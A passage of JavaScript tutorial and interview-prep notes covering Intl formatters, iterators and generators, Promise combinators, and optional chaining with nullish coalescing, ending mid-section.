## **10. Intl.RelativeTimeFormat**

Formats **time relative to now**.

```js
const rtf = new Intl.RelativeTimeFormat('en', { numeric: 'auto' });
rtf.format(-3, 'day'); // "3 days ago"
rtf.format(2, 'hour'); // "in 2 hours"
```

Units: `second`, `minute`, `hour`, `day`, `week`, `month`, `quarter`, `year`.

---

## **11. Intl.DisplayNames**

Provides localized names for languages, regions, currencies, scripts.

```js
const names = new Intl.DisplayNames(['en'], { type: 'language' });
names.of('fr'); // "French"

const countries = new Intl.DisplayNames(['fr'], { type: 'region' });
countries.of('US'); // "États-Unis"
```

---

## **12. Intl.Segmenter**

Used for **word segmentation** — useful in text editors, translators, or tokenizers.

```js
const segmenter = new Intl.Segmenter('en', { granularity: 'word' });
const input = "Hello world!";
for (const seg of segmenter.segment(input)) {
  console.log(seg.segment);
}
```

Output:

```
Hello
world
!
```

---

## **13. Collation Sensitivity Levels**

| Option      | Description                     | Example                |
| ----------- | ------------------------------- | ---------------------- |
| **base**    | Ignores accents and case        | `a` = `A` = `á`        |
| **accent**  | Ignores case only               | `a` ≠ `á`, `a` = `A`   |
| **case**    | Case-sensitive, ignores accents | `a` ≠ `A`, `a` = `á`   |
| **variant** | Case + accent-sensitive         | All differences matter |

---

## **14. Numeric Sorting**

Without Intl.Collator:

```js
["2", "10", "1"].sort(); // ["1", "10", "2"] ❌ (lexical)
```

With Intl.Collator:

```js
["2", "10", "1"].sort(new Intl.Collator(undefined, { numeric: true }).compare);
// ["1", "2", "10"] ✅
```

---

## **15. Fallbacks and Locale Negotiation**

If the requested locale isn’t supported, the engine **falls back**.

```js
new Intl.NumberFormat(['fr-CA', 'fr', 'en']).resolvedOptions().locale;
// → "fr-CA" if supported, else "fr", else "en"
```

You can check available locales:

```js
Intl.DateTimeFormat.supportedLocalesOf(['de', 'jp']);
// ["de"]
```

---

## **16. Formatting Options Summary**

| Formatter              | Key Options                                                      | Example                    |
| ---------------------- | ---------------------------------------------------------------- | -------------------------- |
| **NumberFormat**       | `style`, `currency`, `notation`, `compactDisplay`, `signDisplay` | Currency, percent, compact |
| **DateTimeFormat**     | `year`, `month`, `day`, `weekday`, `hour`, `timeZone`            | Localized date/time        |
| **Collator**           | `sensitivity`, `numeric`, `ignorePunctuation`                    | Sorting                    |
| **ListFormat**         | `style`, `type`                                                  | “and/or” lists             |
| **RelativeTimeFormat** | `numeric`, `style`                                               | “yesterday”, “in 3 days”   |
| **DisplayNames**       | `type`, `languageDisplay`                                        | “USD → US Dollar”          |
| **PluralRules**        | `type` (`cardinal`, `ordinal`)                                   | “1st, 2nd” forms           |
| **Segmenter**          | `granularity` (`grapheme`, `word`, `sentence`)                   | Word segmentation          |

---

## **17. Real-World Use Cases**

| Scenario                       | Intl Feature              |
| ------------------------------ | ------------------------- |
| Displaying localized date/time | `Intl.DateTimeFormat`     |
| Showing user’s local currency  | `Intl.NumberFormat`       |
| Sorting localized names        | `Intl.Collator`           |
| Translating plural messages    | `Intl.PluralRules`        |
| Showing “5 minutes ago”        | `Intl.RelativeTimeFormat` |
| Building multi-language UIs    | `Intl.DisplayNames`       |
| Word counting in text editors  | `Intl.Segmenter`          |

---

## **18. Rapid-Fire Interview Questions**

### **Basics**

1. What does `Intl` stand for?
2. What’s the use of `Intl.NumberFormat`?
3. How does `Intl.DateTimeFormat` handle time zones?
4. Which `Intl` API formats “3 days ago”?
5. How do you format currency in Japanese Yen?

---

### **Intermediate**

6. How does `Intl.Collator` differ from `.localeCompare()`?
7. Which API determines pluralization category?
8. What’s the difference between `numeric: "auto"` and `numeric: "always"` in `RelativeTimeFormat`?
9. How does `Intl.ListFormat` handle “and” vs “or”?
10. Can `Intl.NumberFormat` handle compact notation like “1K”?

---

### **Advanced**

11. How to check which locales are supported by a formatter?
12. What’s `resolvedOptions()` used for?
13. What is fallback locale resolution?
14. How to segment sentences using Intl?
15. How do you pluralize ordinal numbers (1st, 2nd, 3rd) using Intl?

---

## **19. Practical Example: Localized Dashboard**

```js
const userLocale = navigator.language; // e.g. "en-IN"
const now = new Date();
const income = 25000.5;

console.log(
  new Intl.DateTimeFormat(userLocale, { dateStyle: 'full' }).format(now)
);

console.log(
  new Intl.NumberFormat(userLocale, { style: 'currency', currency: 'INR' }).format(income)
);
```

Output (in India):

```
Tuesday, 2 December 2025
₹25,000.50
```

---

## **20. Summary Table**

| Intl Object            | Purpose                    | Example Output             |
| ---------------------- | -------------------------- | -------------------------- |
| **NumberFormat**       | Localized numbers/currency | `₹1,00,000.00`             |
| **DateTimeFormat**     | Localized dates            | `02/12/2025`, `2 Dec 2025` |
| **Collator**           | Compare/sort strings       | `["a","ä","z"]`            |
| **PluralRules**        | Plural categories          | `"one"`, `"few"`           |
| **ListFormat**         | Join lists properly        | `"A, B, and C"`            |
| **RelativeTimeFormat** | Time diffs                 | `"5 minutes ago"`          |
| **DisplayNames**       | Local names                | `"United States"`          |
| **Segmenter**          | Split text correctly       | `["Hello", "world", "!"]`  |

---

## **21. Final Recap**

* `Intl` provides **native, locale-aware** tools for formatting and comparison.
* Eliminates the need for manual string manipulation or external libraries.
* Covers **numbers, dates, currencies, pluralization, lists, and more.**
* Always specify a **locale**, and use **options** for exact behavior.
* Fallbacks ensure graceful degradation across regions.

---

## **22. One-Liner Summary**

> **Intl = built-in global formatting engine** — handle every language, number, date, and text difference without reinventing it.


# 🔁 **Iterators & Generators in JavaScript — Full Deep-Dive**

Iterators and Generators are **core to modern JS’s iteration protocol** — the foundation behind `for...of`, spread syntax, async loops, and even `await`.

We’ll go through every detail — **protocols, custom iterator design, generator internals, `yield`, `return()`, `throw()`, async generators**, and interview-level traps.

---

## 🧠 1. What Are Iterators?

An **iterator** is an object that provides a **sequential access interface** to a collection — one element at a time.

It must have a method called **`next()`** that returns an object of the form:

```js
{ value: <any>, done: <boolean> }
```

### Example:

```js
const arr = [10, 20, 30]
const it = arr[Symbol.iterator]()

it.next() // { value: 10, done: false }
it.next() // { value: 20, done: false }
it.next() // { value: 30, done: false }
it.next() // { value: undefined, done: true }
```

That’s literally how `for...of` and spread `...` work under the hood.

---

## ⚙️ 2. The Two Protocols: Iterable & Iterator

| Protocol     | Requirement                                                         | Example                                               |
| ------------ | ------------------------------------------------------------------- | ----------------------------------------------------- |
| **Iterable** | Object must have `Symbol.iterator` method returning an **iterator** | Arrays, Sets, Maps, Strings                           |
| **Iterator** | Object must have `next()` returning `{value, done}`                 | The actual iterator returned by `[Symbol.iterator]()` |

### Example:

```js
const iterable = {
  data: [1, 2, 3],
  [Symbol.iterator]() {
    let i = 0
    return {
      next: () => ({
        value: this.data[i],
        done: i++ >= this.data.length
      })
    }
  }
}

for (const x of iterable) console.log(x)
```

---

## 🔩 3. Built-in Iterables

| Built-in Type   | Iterable? | Iterator Behavior             |
| --------------- | --------- | ----------------------------- |
| Array           | ✅         | Iterates elements             |
| String          | ✅         | Iterates characters           |
| Set             | ✅         | Iterates values               |
| Map             | ✅         | Iterates `[key, value]` pairs |
| Object          | ❌         | Not iterable by default       |
| TypedArray      | ✅         | Iterates numeric values       |
| DOM collections | ✅ (often) | NodeList, etc.                |

---

## ⚔️ 4. `for...of` vs `for...in`

| Feature                 | `for...of`         | `for...in`        |
| ----------------------- | ------------------ | ----------------- |
| Iterates                | Values             | Keys (enumerable) |
| Works on                | Iterable objects   | Any object        |
| Uses `Symbol.iterator`? | ✅ Yes              | ❌ No              |
| Order guaranteed?       | Yes (defined)      | No                |
| Example                 | `for (x of [1,2])` | `for (k in obj)`  |

---

## 🔁 5. Custom Iterator Example

```js
const counter = {
  start: 1,
  end: 5,
  [Symbol.iterator]() {
    let current = this.start
    const end = this.end
    return {
      next() {
        if (current <= end) {
          return { value: current++, done: false }
        } else {
          return { done: true }
        }
      }
    }
  }
}

for (const n of counter) console.log(n)
```

---

## ⚙️ 6. Why We Needed Generators

Writing custom iterators manually is messy.
Generators simplify it by **auto-handling state and iterator logic**.

---

## ⚡ 7. What Is a Generator Function?

A **generator** is a special function that can **pause and resume** execution.

Declared with a `*` (star):

```js
function* gen() {
  yield 1
  yield 2
  yield 3
}
```

When called, it **doesn’t run immediately**.
It returns a **generator object**, which is both:

* **Iterable** (has `[Symbol.iterator]()`)
* **Iterator** (has `next()`)

---

## 🧩 8. Using Generators

```js
function* numbers() {
  yield 10
  yield 20
  yield 30
}

const it = numbers()
console.log(it.next()) // { value: 10, done: false }
console.log(it.next()) // { value: 20, done: false }
console.log(it.next()) // { value: 30, done: false }
console.log(it.next()) // { value: undefined, done: true }
```

---

## 🧱 9. Generators Are Lazy

They don’t precompute values; they yield them **on demand**.

```js
function* count(n) {
  for (let i = 1; i <= n; i++) yield i
}
for (const x of count(3)) console.log(x)
```

Output:

```
1
2
3
```

---

## 🧭 10. `yield` Keyword

* Pauses execution, sends value out.
* When `.next()` is called again, execution resumes **after** that `yield`.

```js
function* demo() {
  console.log("start")
  yield 1
  console.log("after first")
  yield 2
  console.log("done")
}

const it = demo()
it.next() // logs "start"
it.next() // logs "after first"
it.next() // logs "done"
```

---

## ⚙️ 11. Passing Values *into* Generators

You can send values **back** into a generator using `.next(value)`.

```js
function* greet() {
  const name = yield "What's your name?"
  return `Hello, ${name}`
}

const it = greet()
console.log(it.next().value) // "What's your name?"
console.log(it.next("Arjuna").value) // "Hello, Arjuna"
```

---

## ⚔️ 12. Generator Lifecycle Control: `.return()` & `.throw()`

### `.return(value)`

Stops generator and sets `done:true`.

```js
function* demo() {
  yield 1
  yield 2
}
const it = demo()
it.next() // { value:1, done:false }
it.return("stop") // { value:"stop", done:true }
it.next() // { value:undefined, done:true }
```

### `.throw(error)`

Throws inside the generator.

```js
function* test() {
  try {
    yield 1
  } catch (err) {
    console.log("caught:", err)
  }
}
const g = test()
g.next()
g.throw("Error!") // caught: Error!
```

---

## ⚡ 13. Generators Are Iterables Themselves

```js
function* nums() {
  yield 1
  yield 2
}
const g = nums()
g[Symbol.iterator]() === g // true
```

That’s why you can directly use:

```js
for (const n of nums()) console.log(n)
```

---

## 🧩 14. Infinite Iterators

Generators can yield endlessly — perfect for streams or sequences.

```js
function* infiniteCounter() {
  let i = 0
  while (true) yield i++
}
const it = infiniteCounter()
it.next().value // 0
it.next().value // 1
```

Use cautiously; never iterate fully (`for...of` would never end).

---

## 🧮 15. Combining Generators (`yield*`)

Delegates iteration to another generator or iterable.

```js
function* inner() {
  yield "A"
  yield "B"
}
function* outer() {
  yield 1
  yield* inner()
  yield 2
}
[...outer()] // [1, "A", "B", 2]
```

---

## 🧠 16. Generator Return Value via Spread or For-Of

* `return` value is **not yielded**
* Only visible via `.next()` result, not iteration

```js
function* demo() {
  yield 1
  return 99
  yield 2
}
[...demo()] // [1]
```

---

## ⚙️ 17. Practical Use Cases

| Use Case              | Example                              |
| --------------------- | ------------------------------------ |
| Custom lazy sequence  | Fibonacci, counters                  |
| Stream-like iteration | Infinite loops without memory blowup |
| Replacing callbacks   | Controlled async flow                |
| Tree traversal        | DFS using yield recursion            |
| Data pipeline         | Stepwise data transformation         |

Example: Fibonacci

```js
function* fib(limit) {
  let [a, b] = [0, 1]
  while (a <= limit) {
    yield a
    ;[a, b] = [b, a + b]
  }
}
[...fib(10)] // [0,1,1,2,3,5,8]
```

---

## ⚙️ 18. Async Generators (`async function*`)

Async generators combine async-await with yield.

```js
async function* stream() {
  yield await Promise.resolve(1)
  yield await Promise.resolve(2)
}

for await (const v of stream()) console.log(v)
```

### Behavior:

* Returns **AsyncIterator**
* `next()` returns a **Promise**
* Used with `for await...of`

---

## 🧩 19. Async Generator vs Sync Generator

| Feature            | Generator       | Async Generator          |
| ------------------ | --------------- | ------------------------ |
| Function keyword   | `function*`     | `async function*`        |
| Returned value     | Iterator        | AsyncIterator            |
| `next()` returns   | `{value, done}` | `Promise<{value, done}>` |
| Loop keyword       | `for...of`      | `for await...of`         |
| `yield` expression | Normal value    | Can await Promises       |

---

## 🧱 20. Generator Delegation with Async

```js
async function* outer() {
  yield 1
  yield* inner()
  yield 3
}
async function* inner() {
  yield 2
}
for await (const v of outer()) console.log(v)
```

Output:

```
1  
2  
3
```

---

## ⚔️ 21. Real-World Async Example — Streaming API

```js
async function* fetchPages(total) {
  for (let i = 1; i <= total; i++) {
    const res = await fetch(`/api/page/${i}`)
    yield await res.json()
  }
}

for await (const page of fetchPages(3)) {
  console.log(page)
}
```

---

## 🧩 22. Interview-Level Comparison

| Topic           | Iterator             | Generator               |
| --------------- | -------------------- | ----------------------- |
| Defined by      | Object with `next()` | `function*`             |
| Iteration State | Manual               | Automatic               |
| Laziness        | Manual               | Built-in                |
| Complexity      | High                 | Low                     |
| Control         | Full                 | Controlled by engine    |
| Return handling | Manual               | Automatic               |
| Async Support   | No                   | Yes (`async function*`) |

---

## 🧠 23. Rapid Fire (Interview Mode)

1. What is the return type of `next()`? → `{ value, done }`
2. Are generators iterable? → Yes.
3. Can a generator be both iterable and iterator? → Yes.
4. Can you use `yield` inside normal functions? → No.
5. How to delegate iteration? → `yield*`
6. What does `.throw()` do? → Injects an error inside generator.
7. What’s the return value of a generator’s `return()`? → `{ value, done: true }`
8. Is `yield` synchronous or async? → Depends on function type.
9. Difference between `for...in` and `for...of`? → `for...in` → keys; `for...of` → values.
10. What does async generator’s `next()` return? → Promise.

---

## ⚙️ 24. Common Traps

### Trap 1: Return ignored in spread

```js
function* g() {
  yield 1
  return 2
}
[...g()] // [1]
```

### Trap 2: Missing `yield` in async function

```js
async function* gen() { await 1; yield 2 }
```

### Trap 3: Object not iterable

```js
for (const x of {a:1,b:2}) {} // ❌ TypeError
```

### Trap 4: Infinite loop from careless generator

```js
function* infinite() { while(true) yield 1 }
```

---

## 🔍 25. Diagram — Generator Flow

```
Call generator() → returns iterator
   ↓
.next() → runs until first yield
   ↓
.yield returns value → paused
   ↓
.next(val) → resumes with val
   ↓
.repeat until done:true
```

---

## 🧩 26. Generator Composition Pattern

```js
function* pipeline(input) {
  for (const x of input) {
    yield x * 2
  }
}

function* filterEven(iter) {
  for (const x of iter) {
    if (x % 2 === 0) yield x
  }
}

const data = [1, 2, 3, 4, 5]
const result = [...filterEven(pipeline(data))] // [4,8]
```

---

## ⚡ Final Summary

| Feature                | Iterators                         | Generators                |
| ---------------------- | --------------------------------- | ------------------------- |
| What                   | Object with `next()`              | Function that yields      |
| Creation               | Manual                            | Automatic via `function*` |
| Laziness               | Manual                            | Built-in                  |
| Pausing                | No                                | Yes (`yield`)             |
| Delegation             | Manual chaining                   | `yield*`                  |
| Async Support          | ❌                                 | ✅ via `async function*`   |
| Usable with `for...of` | If implements `[Symbol.iterator]` | Always yes                |
| State Handling         | Manual counters                   | Auto resume points        |

---

## 🧠 TL;DR

* Iterators define **how to get next value**.
* Generators are **iterators made easy**.
* `yield` pauses, `next()` resumes.
* `yield*` delegates.
* Async generators combine `await` + `yield`.
* `for...of` consumes iterables; `for await...of` consumes async ones.
* They power **streams, pipelines, and lazy computation**.

---


# ⚙️ **Promise Combinators — `all`, `race`, `allSettled`, `any` (Deep-Dive Mastery)**

These four combinators are the **core of asynchronous orchestration in JavaScript**, enabling you to manage **multiple promises** efficiently.

They’re essential for interviews, async-heavy systems (APIs, loaders, parallel tasks), and performance optimization.

Let’s dissect **each one** — their internals, behavior, rejection rules, edge cases, and interview comparisons.

---

## 🧠 1. Foundation — What Are Promise Combinators?

When you deal with multiple async tasks like:

```js
const p1 = fetch('/user')
const p2 = fetch('/posts')
const p3 = fetch('/comments')
```

You often need to **combine** or **coordinate** their results.

JavaScript provides 4 key **static methods** on the `Promise` class for this:

| Method               | Resolves When   | Rejects When  | Returns                                  |
| -------------------- | --------------- | ------------- | ---------------------------------------- |
| `Promise.all`        | All fulfilled   | Any reject    | Array of values                          |
| `Promise.allSettled` | All settled     | Never rejects | Array of results (status + value/reason) |
| `Promise.race`       | First settled   | First settled | Single value/reason                      |
| `Promise.any`        | First fulfilled | All reject    | Single value                             |

---

## ⚙️ 2. `Promise.all()`

---

### ✅ Definition

`Promise.all(iterable)` runs all promises in parallel,
and **resolves when all succeed**, or **rejects immediately** if any fail.

### Example:

```js
const p1 = Promise.resolve("A")
const p2 = Promise.resolve("B")
const p3 = Promise.resolve("C")

Promise.all([p1, p2, p3]).then(console.log)
// ["A", "B", "C"]
```

---

### ⚙️ Behavior

* Executes all promises **in parallel**.
* Returns a **new promise**.
* Result array order = **input order**, not completion order.
* If *any* promise rejects → whole combinator rejects.

---

### ⚠️ Example — One Reject Kills All

```js
const p1 = Promise.resolve(1)
const p2 = Promise.reject("Error")
const p3 = Promise.resolve(3)

Promise.all([p1, p2, p3])
  .then(console.log)
  .catch(console.error) // "Error"
```

⚠️ Other promises may still run, but their results are **ignored**.

---

### ✅ Use Cases

| Use Case                             | Description                                  |
| ------------------------------------ | -------------------------------------------- |
| Parallel API calls                   | `await Promise.all([getUser(), getPosts()])` |
| Batch processing                     | Run multiple tasks together                  |
| Waiting for all animations to finish | Synchronize UI updates                       |

---

### ⚙️ Internal Behavior

```text
if all fulfilled → resolve(values[])
if any rejected → reject(reason)
```

---

### 🧩 Example with `await`

```js
async function loadData() {
  const [user, posts] = await Promise.all([
    fetch('/user').then(r => r.json()),
    fetch('/posts').then(r => r.json())
  ])
  console.log(user, posts)
}
```

✅ Fast because requests run **concurrently**.

---

### ⚙️ Common Pitfall — Sequential vs Parallel

❌ Sequential (slower):

```js
const user = await fetch('/user')
const posts = await fetch('/posts')
```

✅ Parallel (faster):

```js
const [user, posts] = await Promise.all([
  fetch('/user'),
  fetch('/posts')
])
```

---

## ⚙️ 3. `Promise.allSettled()`

---

### ✅ Definition

Waits for **all promises to settle** (either fulfilled or rejected),
and **never rejects**.

### Example:

```js
const p1 = Promise.resolve("A")
const p2 = Promise.reject("B")
const p3 = Promise.resolve("C")

Promise.allSettled([p1, p2, p3])
  .then(console.log)
```

Output:

```js
[
  { status: "fulfilled", value: "A" },
  { status: "rejected", reason: "B" },
  { status: "fulfilled", value: "C" }
]
```

---

### ⚙️ Behavior

* Always **resolves**.
* Each result object includes:

  * `status`: `"fulfilled"` or `"rejected"`
  * `value` (if fulfilled)
  * `reason` (if rejected)
* Runs **all promises in parallel**.

---

### ✅ Use Cases

| Scenario                                             | Reason                             |
| ---------------------------------------------------- | ---------------------------------- |
| Fetch multiple APIs but handle failures individually | Continue processing                |
| Cleanup tasks (some may fail)                        | You still need results             |
| Bulk validation                                      | Don’t short-circuit on one failure |

---

### ⚙️ Example — Handle All Outcomes

```js
const results = await Promise.allSettled([
  fetch('/a'),
  fetch('/b'),
  fetch('/c')
])

for (const result of results) {
  if (result.status === "fulfilled") {
    console.log("OK:", result.value)
  } else {
    console.error("Fail:", result.reason)
  }
}
```

---

## ⚙️ 4. `Promise.race()`

---

### ✅ Definition

`Promise.race(iterable)` resolves or rejects **as soon as the first promise settles**.

### Example:

```js
const fast = new Promise(res => setTimeout(() => res("fast"), 100))
const slow = new Promise(res => setTimeout(() => res("slow"), 500))

Promise.race([fast, slow]).then(console.log)
// "fast"
```

---

### ⚙️ Behavior

* Returns the result of the **first settled** promise (fulfilled or rejected).
* The rest are ignored.
* Doesn’t cancel others (they still run, just ignored).

---

### ⚠️ Example — Rejection Wins Too

```js
const p1 = new Promise((_, rej) => setTimeout(() => rej("Error"), 100))
const p2 = new Promise(res => setTimeout(() => res("Success"), 200))

Promise.race([p1, p2])
  .then(console.log)
  .catch(console.error) // "Error"
```

---

### ✅ Use Cases

| Scenario          | Reason                                  |
| ----------------- | --------------------------------------- |
| Timeouts          | Whichever finishes first wins           |
| Competing tasks   | Race between sources (cache vs network) |
| Fallback handling | Return first available result           |

---

### ⚙️ Timeout Example

```js
function timeout(ms) {
  return new Promise((_, rej) => setTimeout(() => rej("Timeout!"), ms))
}

Promise.race([fetch('/api'), timeout(3000)])
  .then(res => res.json())
  .catch(console.error)
```

✅ Auto-fails after 3 seconds.

---

## ⚙️ 5. `Promise.any()`

---

### ✅ Definition

`Promise.any(iterable)` resolves as soon as **any promise fulfills**.
It only rejects if **all promises reject**.

---

### Example:

```js
const p1 = Promise.reject("A")
const p2 = Promise.resolve("B")
const p3 = Promise.reject("C")

Promise.any([p1, p2, p3]).then(console.log)
// "B"
```

---

### ⚙️ Behavior

* Resolves with first **fulfilled** result.
* Ignores rejections until all fail.
* If all reject → rejects with `AggregateError` (array of all reasons).

---

### ⚙️ Example — All Fail

```js
Promise.any([
  Promise.reject("Err1"),
  Promise.reject("Err2")
])
.catch(e => console.log(e.errors)) // ["Err1", "Err2"]
```

---

### ✅ Use Cases

| Scenario                        | Reason                       |
| ------------------------------- | ---------------------------- |
| Multiple fallback servers       | Return first success         |
| CDN fallback                    | First available resource     |
| Race between cached and network | Use whichever succeeds first |

---

## ⚙️ 6. Comparison Summary

| Method         | Resolves When   | Rejects When  | Result Type                       | Reject Behavior   |
| -------------- | --------------- | ------------- | --------------------------------- | ----------------- |
| **all**        | All fulfilled   | Any rejected  | Array of values                   | Immediate         |
| **allSettled** | All settled     | Never         | Array of `{status, value/reason}` | N/A               |
| **race**       | First settled   | First settled | Single value/reason               | First result wins |
| **any**        | First fulfilled | All rejected  | Single value                      | `AggregateError`  |

---

## ⚙️ 7. Example — Visual Comparison

### Input:

```js
const a = new Promise(res => setTimeout(() => res("A"), 100))
const b = new Promise(res => setTimeout(() => res("B"), 200))
const c = new Promise((_, rej) => setTimeout(() => rej("C failed"), 150))
```

### Output Behavior:

| Method                        | Output                  | Time  | Comment              |
| ----------------------------- | ----------------------- | ----- | -------------------- |
| `Promise.all([a,b,c])`        | ❌ Reject “C failed”     | 150ms | Stops early          |
| `Promise.allSettled([a,b,c])` | ✅ [{...}, {...}, {...}] | 200ms | Waits all            |
| `Promise.race([a,b,c])`       | ✅ "A"                   | 100ms | Fastest settles wins |
| `Promise.any([a,b,c])`        | ✅ "A"                   | 100ms | First success wins   |

---

## ⚙️ 8. Error Aggregation — `AggregateError` (for `Promise.any()`)

```js
try {
  await Promise.any([
    Promise.reject("server1 down"),
    Promise.reject("server2 down")
  ])
} catch (e) {
  console.log(e instanceof AggregateError) // true
  console.log(e.errors) // ["server1 down", "server2 down"]
}
```

---

## ⚙️ 9. Combining Them

### Example — `any()` + `allSettled()`

Run multiple sources, get first success but log all results later.

```js
const tasks = [api1(), api2(), api3()]

Promise.any(tasks)
  .then(res => console.log("First success:", res))
  .finally(() => Promise.allSettled(tasks).then(console.log))
```

---

## ⚙️ 10. Real-World Scenarios

| Scenario                              | Recommended Method     |
| ------------------------------------- | ---------------------- |
| Load multiple APIs, all must succeed  | `Promise.all()`        |
| Load APIs but handle partial failures | `Promise.allSettled()` |
| Compete between fast/slow sources     | `Promise.race()`       |
| Multiple servers, first to succeed    | `Promise.any()`        |
| Wait for animations to complete       | `Promise.all()`        |
| Set timeout for async call            | `Promise.race()`       |
| Handle all outcomes safely            | `Promise.allSettled()` |

---

## ⚙️ 11. Microtask Queue & Timing

All Promise combinators **use the microtask queue**.

Even if all promises are already resolved,
the `.then()` or `.catch()` callback always runs asynchronously (after current stack).

```js
Promise.all([Promise.resolve(1)]).then(() => console.log("microtask"))
console.log("sync")
// Output: sync → microtask
```

---

## ⚙️ 12. Rapid Fire (Interview Mode)

| Question                            | Answer                                                   |
| ----------------------------------- | -------------------------------------------------------- |
| Promise.all rejects if?             | Any one rejects                                          |
| Promise.any rejects if?             | All reject                                               |
| Promise.allSettled rejects?         | Never                                                    |
| Promise.race returns?               | First settled result (success or fail)                   |
| all vs allSettled difference?       | all rejects early, allSettled waits all                  |
| any vs race difference?             | any waits for first success; race waits for first settle |
| Promise.any error type?             | `AggregateError`                                         |
| Order of results in Promise.all?    | Input order                                              |
| Promise.all cancels other promises? | No, just ignores them                                    |
| Do combinators run in parallel?     | Yes (immediately starts all)                             |

---

## ⚙️ 13. Summary Table

| Method                 | Waits for     | Rejects       | Returns        | Use Case                  |
| ---------------------- | ------------- | ------------- | -------------- | ------------------------- |
| **Promise.all**        | All success   | One fail      | Values array   | All-or-nothing operations |
| **Promise.allSettled** | All settled   | Never         | Status array   | Partial results           |
| **Promise.race**       | First settled | First settled | Single result  | Competing tasks, timeouts |
| **Promise.any**        | First success | All fail      | Single success | Fallback strategies       |

---

# ⚡ Final Takeaway

✅ **`Promise.all()`** → “Wait for *everything* or fail fast.”
✅ **`Promise.allSettled()`** → “Wait for *everything*, no matter what.”
✅ **`Promise.race()`** → “Whichever finishes first wins.”
✅ **`Promise.any()`** → “Whichever *succeeds* first wins.”

**Rule of Thumb:**

> “Use `all` when you need all.
> Use `any` when you need one.
> Use `race` when time matters.
> Use `allSettled` when everything matters.”

---

# ⚙️ **Optional Chaining (`?.`) & Nullish Coalescing (`??`) — Full Deep-Dive**

Both of these were introduced in **ES2020 (ES11)** to fix one of JavaScript’s most annoying problems:
having to constantly check for `undefined` or `null` before accessing properties or assigning defaults.

This topic is crucial — especially for **safe property access**, **default handling**, and **React/TypeScript defensive coding**.

Let’s go full detail — internal logic, operator precedence, edge cases, and interview traps.

---

## 🧠 1. The Core Problem

Before ES11:

```js
const user = {}
console.log(user.profile.name) // ❌ TypeError: Cannot read properties of undefined
```

You’d write ugly chains like:

```js
if (user && user.profile && user.profile.name) { ... }
```

ES2020 fixed that with **Optional Chaining (`?.`)**
and **Nullish Coalescing (`??`)** for safe fallback handling.

---

# 🔹 2. OPTIONAL CHAINING (`?.`)

---

## ⚙️ 2.1 Definition

`?.` allows you to safely access deeply nested properties without throwing an error
if any part of the chain is `null` or `undefined`.

### Syntax:

```js
object?.property
object?.[expression]
object?.method?.()
```

---

## ⚙️ 2.2 Basic Example

```js
const user = { profile: { name: "Arjuna" } }
console.log(user?.profile?.name) // "Arjuna"
console.log(user?.address?.city) // undefined ✅ (no error)
```

If any part before `?.` is **nullish** (`null` or `undefined`),
the expression short-circuits → returns `undefined`.

---

## ⚙️ 2.3 Variants

| Form              | Description            | Example             |
| ----------------- | ---------------------- | ------------------- |
| `obj?.prop`       | Access property safely | `user?.profile`     |
| `obj?.[expr]`     | Dynamic key access     | `user?.[key]`       |
| `obj?.method?.()` | Safe method call       | `user?.getName?.()` |

---

### Example — Dynamic Access

```js
const key = "name"
const user = { name: "Arjuna" }
console.log(user?.[key]) // "Arjuna"
console.log(user?.["missing"]) // undefined
```

---

## ⚙️ 2.4 Short-Circuit Behavior

Optional chaining stops evaluation **immediately**
if the left side is `null` or `undefined`.

```js
const user = null
console.log(user?.profile?.name) // undefined
```

Right-hand expressions after `?.` are **not executed**.

---

### Example — No Function Call

```js
const user = null
user?.sayHi() // safely skipped, no TypeError
```

If `user` were undefined, this would **not** even call the function.

---

## ⚙️ 2.5 Nested Example

```js
const data = {
  user: {
    address: {
      city: "Dehradun"
    }
  }
}

console.log(data?.user?.address?.city) // "Dehradun"
console.log(data?.account?.email)      // undefined (safe)
```

---

## ⚙️ 2.6 Optional Chaining in Function Calls

```js
const user = {
  greet() { return "Hello" }
}
console.log(user.greet?.()) // "Hello"

const empty = {}
console.log(empty.greet?.()) // undefined
```

---

## ⚙️ 2.7 Optional Chaining with Arrays

```js
const users = [{ name: "Arjuna" }]
console.log(users?.[0]?.name) // "Arjuna"
console.log(users?.[1]?.name) // undefined
```

---

## ⚙️ 2.8 Safe DOM Access Example

```js
const btn = document.querySelector("#submit")
btn?.addEventListener("click", handleSubmit)
```

No error if element is missing.

---

## ⚙️ 2.9 Not for Assignment

❌ You **cannot** use `?.` on the left-hand side of assignment:

```js
user?.name = "Rawat" // SyntaxError
```

Optional chaining is **read-only**.

---

## ⚙️ 2.10 Only Skips `null` or `undefined`

It **does not** short-circuit on falsy values like:

* `0`
* `false`
* `""`
* `NaN`

Example:

```js
const obj = { value: 0 }
console.log(obj?.value) // 0 ✅ not skipped
```

---

# 🔸 3. NULLISH COALESCING (`??`)

---

## ⚙️ 3.1 Definition

`??` provides a **default value** *only* when the left operand is `null` or `undefined`.

### Syntax:

```js
value ?? fallback
```

---

## ⚙️ 3.2 Basic Example

```js
const username = null
console.log(username ?? "Guest") // "Guest"
```

---

## ⚙️ 3.3 Difference Between `??` and `||`

| Expression          | `value` | Result    | Reason             |            |                       |
| ------------------- | ------- | --------- | ------------------ | ---------- | --------------------- |
| `value              |         | fallback` | `""`               | `fallback` | empty string is falsy |
| `value ?? fallback` | `""`    | `""`      | not null/undefined |            |                       |

✅ `??` ignores falsy values like `0`, `false`, `""`
and only falls back for **null or undefined**.

---

### Example:

```js
const count = 0
console.log(count || 5) // 5 ❌ (0 is falsy)
console.log(count ?? 5) // 0 ✅ (0 is valid)
```

---

### Example — Boolean Case

```js
const isEnabled = false
console.log(isEnabled || true) // true ❌
console.log(isEnabled ?? true) // false ✅
```

---

## ⚙️ 3.4 Chaining Example

```js
const a = null
const b = undefined
const c = "Hello"

console.log(a ?? b ?? c) // "Hello"
```

---

## ⚙️ 3.5 Real-World Example

```js
const config = {
  theme: null,
  mode: "dark"
}
console.log(config.theme ?? "default") // "default"
console.log(config.mode ?? "default")  // "dark"
```

---

## ⚙️ 3.6 Works with Optional Chaining

They are **often used together** for safe fallback:

```js
const user = {}
const theme = user?.settings?.theme ?? "light"
console.log(theme) // "light"
```

Without it:

```js
user.settings.theme // ❌ TypeError
```

---

# 🧱 4. Operator Precedence & Grouping Rules

This is where developers mess up.

---

## ⚙️ 4.1 Precedence Table (simplified)

| Operator   | Example     | Precedence (High → Low) |    |   |    |   |
| ---------- | ----------- | ----------------------- | -- | - | -- | - |
| `.` / `?.` | `obj?.prop` | 20                      |    |   |    |   |
| `()`       | `func()`    | 20                      |    |   |    |   |
| `??`       | `a ?? b`    | 5                       |    |   |    |   |
| `          |             | `, `&&`                 | `a |   | b` | 4 |

---

## ⚙️ 4.2 Mixing `??` and `||` / `&&` Requires Parentheses

```js
